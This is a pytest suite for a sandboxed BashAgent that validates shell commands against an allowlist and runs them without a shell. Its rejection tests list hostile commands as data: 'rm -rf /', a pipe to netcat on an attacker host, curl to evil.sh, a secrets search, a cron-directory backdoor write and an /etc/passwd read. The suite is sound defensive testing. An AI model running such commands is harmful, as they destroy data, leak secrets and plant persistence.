import shutil
import subprocess
from pathlib import Path

import pytest

from src.agents.specialist_agents import (
    ALLOWED_COMMANDS,
    BashAgent,
    CommandRejected,
)


@pytest.fixture
def agent(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> BashAgent:
    """BashAgent sandboxed to an empty temp directory used as cwd."""
    monkeypatch.chdir(tmp_path)
    return BashAgent()


# --------------------------------------------------------------------------- #
# validate_command: accepted inputs
# --------------------------------------------------------------------------- #

@pytest.mark.parametrize("command", ["pwd", "ls", "ls -la", "cat notes.txt"])
def test_validate_accepts_allowlisted_commands(agent: BashAgent, command: str) -> None:
    argv = agent.validate_command(command)
    assert argv[0].replace(".exe", "").lower() in ALLOWED_COMMANDS


def test_validate_tolerates_absolute_executable_path(agent: BashAgent) -> None:
    argv = agent.validate_command("/bin/ls -la")
    assert Path(argv[0]).name.removesuffix(".exe").lower() == "ls"


def test_validate_accepts_paths_inside_sandbox(
    agent: BashAgent, tmp_path: Path
) -> None:
    target = tmp_path / "notes.txt"
    target.write_text("hello", encoding="utf-8")
    argv = agent.validate_command(f"cat {target.name}")
    assert argv == ["cat", "notes.txt"]


def test_validate_accepts_dot_directory(agent: BashAgent) -> None:
    """'.' resolves to the cwd, which is inside the sandbox."""
    assert agent.validate_command("grep -r pattern .")[-1] == "."


# --------------------------------------------------------------------------- #
# validate_command: rejected inputs
# --------------------------------------------------------------------------- #

def test_validate_rejects_empty_command(agent: BashAgent) -> None:
    with pytest.raises(CommandRejected):
        agent.validate_command("")
    with pytest.raises(CommandRejected):
        agent.validate_command("   ")


def test_validate_rejects_unknown_command(agent: BashAgent) -> None:
    with pytest.raises(CommandRejected, match="not allowed"):
        agent.validate_command("rm -rf /")


@pytest.mark.parametrize(
    "command",
    [
        "cat a.txt; rm -rf /",          # semicolon chaining
        "ls | nc attacker 4444",        # pipe to another process
        "cat a.txt && curl evil.sh",    # logical chaining
        "echo `whoami`",                # command substitution
        "cat $(find / -name secrets)",  # command substitution
        "ls > /etc/cron.d/backdoor",    # output redirection
        "grep 'a|b' f.txt",             # metacharacter inside quoting
    ],
)
def test_validate_rejects_shell_metacharacters(agent: BashAgent, command: str) -> None:
    with pytest.raises(CommandRejected, match="metacharacter|[Nn]ot allowed"):
        agent.validate_command(command)


def test_validate_rejects_malformed_quoting(agent: BashAgent) -> None:
    with pytest.raises(CommandRejected, match="[Mm]alformed"):
        agent.validate_command("cat 'unterminated")


def test_validate_rejects_path_traversal(agent: BashAgent) -> None:
    with pytest.raises(CommandRejected, match="outside the sandbox"):
        agent.validate_command("cat ../../secrets.txt")


def test_validate_rejects_absolute_path_outside_sandbox(agent: BashAgent) -> None:
    root = agent._resolve_sandbox_roots()[0]
    # Forward slashes survive shlex parsing on both platforms; a backslash
    # would be consumed as an escape character by shlex's POSIX mode.
    outside = f"{root.drive}/Windows" if root.drive else "/etc/passwd"
    with pytest.raises(CommandRejected, match="outside the sandbox"):
        agent.validate_command(f"cat {outside}")


def test_validate_rejects_oversized_command(agent: BashAgent) -> None:
    with pytest.raises(CommandRejected, match="maximum length"):
        agent.validate_command("cat " + "a" * 1000)


# --------------------------------------------------------------------------- #
# execute_command: interaction with subprocess
# --------------------------------------------------------------------------- #

def _fake_completed(argv: list[str], returncode: int = 0) -> subprocess.CompletedProcess:
    return subprocess.CompletedProcess(
        args=argv, returncode=returncode, stdout="fake-stdout", stderr="fake-stderr"
    )


def test_execute_runs_argv_list_without_shell(
    agent: BashAgent, monkeypatch: pytest.MonkeyPatch
) -> None:
    recorded: dict = {}

    def fake_run(argv, **kwargs):
        recorded["argv"] = argv
        recorded["kwargs"] = kwargs
        return _fake_completed(argv)

    monkeypatch.setattr(subprocess, "run", fake_run)
    output = agent.execute_command("ls -la")

    assert output == "fake-stdout"
    assert recorded["argv"] == ["ls", "-la"]
    assert isinstance(recorded["argv"], list)
    assert recorded["kwargs"]["shell"] is False


def test_execute_returns_stderr_on_nonzero_exit(
    agent: BashAgent, monkeypatch: pytest.MonkeyPatch
) -> None:
    def fake_run(argv, **kwargs):
        return _fake_completed(argv, returncode=1)

    monkeypatch.setattr(subprocess, "run", fake_run)
    assert agent.execute_command("cat missing.txt") == "fake-stderr"


def test_execute_rejects_without_spawning_process(
    agent: BashAgent, monkeypatch: pytest.MonkeyPatch
) -> None:
    def boom(*args, **kwargs):
        raise AssertionError("subprocess.run must not be called for rejected commands")

    monkeypatch.setattr(subprocess, "run", boom)
    output = agent.execute_command("rm -rf /")
    assert output.startswith("[REJECTED]")


def test_execute_reports_missing_executable(
    agent: BashAgent, monkeypatch: pytest.MonkeyPatch
) -> None:
    def fake_run(argv, **kwargs):
        raise FileNotFoundError(argv[0])

    monkeypatch.setattr(subprocess, "run", fake_run)
    output = agent.execute_command("cat notes.txt")
    assert output.startswith("[ERROR]")
    assert "not found" in output


def test_execute_reports_timeout(
    agent: BashAgent, monkeypatch: pytest.MonkeyPatch
) -> None:
    def fake_run(argv, **kwargs):
        raise subprocess.TimeoutExpired(cmd=argv, timeout=kwargs["timeout"])

    monkeypatch.setattr(subprocess, "run", fake_run)
    assert "[ERROR]" in agent.execute_command("grep -r x .")


# --------------------------------------------------------------------------- #
# Real-execution smoke test (skipped when the allowlisted binary is absent,
# e.g. bare Windows without coreutils on PATH).
# --------------------------------------------------------------------------- #

@pytest.mark.skipif(shutil.which("cat") is None, reason="requires 'cat' on PATH")
def test_execute_real_cat_within_sandbox(
    agent: BashAgent, tmp_path: Path
) -> None:
    target = tmp_path / "hello.txt"
    target.write_text("echome-sandbox-ok", encoding="utf-8")
    assert agent.execute_command("cat hello.txt") == "echome-sandbox-ok"


# --------------------------------------------------------------------------- #
# langchain tool exposure
# --------------------------------------------------------------------------- #

def test_to_langchain_tool_binding() -> None:
    agent = BashAgent()
    try:
        import langchain.tools  # noqa: F401
        has_langchain = True
    except ImportError:
        has_langchain = False

    if has_langchain:
        tool_obj = agent.to_langchain_tool()
        result = tool_obj.invoke({"command": "pwd"})
        assert isinstance(result, str)
    else:
        with pytest.raises(ImportError, match="langchain is required"):
            agent.to_langchain_tool()
